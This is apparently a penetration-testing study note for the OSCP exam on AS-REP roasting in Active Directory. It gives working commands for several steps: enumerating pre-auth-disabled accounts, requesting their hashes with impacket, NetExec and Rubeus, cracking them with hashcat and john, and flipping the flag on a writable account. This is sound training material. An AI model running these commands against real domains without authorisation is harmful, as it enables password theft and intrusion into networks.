# AS-REP Roasting

## When

An account has **Kerberos pre-authentication disabled** (`DONT_REQ_PREAUTH`). The KDC then returns an AS-REP encrypted with the user's password hash, without asking for any proof of identity.

## Goal

Get the AS-REP hash of a pre-auth-disabled account and crack it offline. No credentials are needed for the request itself.

## Enumeration

### Find the accounts

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --query "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" "sAMAccountName"
```

> `4194304` is `DONT_REQ_PREAUTH`. The filter uses the LDAP bitwise matching rule `1.2.840.113556.1.4.803`.

```powershell
Get-DomainUser -PreauthNotRequired | select samaccountname
```

> PowerView equivalent, from a host. See [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/Powerview.ps1|Powerview.ps1]].

> BloodHound shows the same accounts as **AS-REP Roastable**.

## Attacks

### 1. With credentials

```shell
impacket-GetNPUsers -dc-ip <dc-ip> -request -outputfile asrep.hash <domain>/<user>:'<pass>'
```

> `-request` is what asks for the AS-REP. Without it you only get the list of vulnerable accounts.

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> --asreproast asrep.txt
```

> Same result through NetExec. Faster when you already have a session open against the DC.

### 2. Without credentials

```shell
impacket-GetNPUsers -dc-ip <dc-ip> -request -usersfile users.txt -outputfile asrep.hash <domain>/
```

> The target is `<domain>/` with a trailing slash and **no username**. This is the form to use when you only have a user list.

```shell
kerbrute userenum -d <domain> --dc <dc-ip> users.txt
```

> Builds the user list first, if you do not have one. See [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/kerbrute|kerbrute]].

### 3. From the target

```powershell
.\Rubeus.exe asreproast /nowrap
```

> `/nowrap` keeps each hash on one line, so it can be copied out of the console. Without it the hash is wrapped and breaks on paste.

```powershell
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.hash
```

> Writes directly in hashcat format.

### 4. Crack

```shell
hashcat -m 18200 asrep.hash <wordlist> -r <rule>
```

> `-m 18200` is `Kerberos 5, etype 23, AS-REP`. The hash starts with `$krb5asrep$23$`.

```shell
john --wordlist=<wordlist> asrep.hash
```

> John detects the format automatically. Use it when hashcat has driver problems.

> `--force` is only needed when hashcat refuses to start (no OpenCL device). On a normal Kali VM it is not required.

## Targeted AS-REP Roasting

With `GenericWrite` or `GenericAll` on a user, you can disable pre-authentication on that account and then roast it.

```powershell
Set-DomainObject -Identity <target-user> -XOR @{useraccountcontrol=4194304}
```

> `-XOR` flips the `DONT_REQ_PREAUTH` bit. PowerView required.

```shell
impacket-GetNPUsers -dc-ip <dc-ip> -request -outputfile asrep.hash <domain>/<target-user>
```

> No password needed for the target: pre-auth is now disabled.

> **Restore the original value afterwards.** Leaving the flag set is a destructive change to the domain, and the exam rules forbid it.

## Dangerous Settings

```text
DONT_REQ_PREAUTH set on an account   # AS-REP roastable
GenericWrite on a user               # targeted AS-REP roasting
Weak password                        # cracks offline in minutes
No lockout on Kerberos               # unlimited offline attempts
```

## Next

| Finding | Go to |
| --- | --- |
| Hash cracked | reuse the password, then `nxc smb <range>` |
| Valid credential | [[OSCP/TTP/🗄️ Active Directory/Playbook\|Assumed Breach]] |
| Account with an SPN | [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting\|Kerberoasting]] |
| Need more users | [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index\|Enumeration]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting|Kerberoasting]]
- [[Rubeus|Rubeus]]
- [[Notes Theory|Notes Theory]]
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/kerbrute|kerbrute]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
